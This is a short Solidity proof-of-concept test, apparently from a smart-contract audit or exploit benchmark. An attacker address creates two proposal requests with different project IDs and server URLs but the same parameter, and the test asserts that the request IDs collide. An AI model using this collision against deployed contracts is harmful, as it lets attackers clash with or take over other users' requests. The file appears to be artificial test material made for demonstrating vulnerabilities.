// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        string memory recParam = "same-rec-param";
        string memory url1 = "https://server-one.example";
        string memory url2 = "https://server-two.example";

        bytes32 p1 = keccak256("project-one");
        bytes32 p2 = keccak256("project-two");

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(p1, recParam, url1);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(p2, recParam, url2);
        vm.stopPrank();

        assertEq(req1, req2, "requestID collision expected when serverURL/projectId omitted from hash");
    }
}
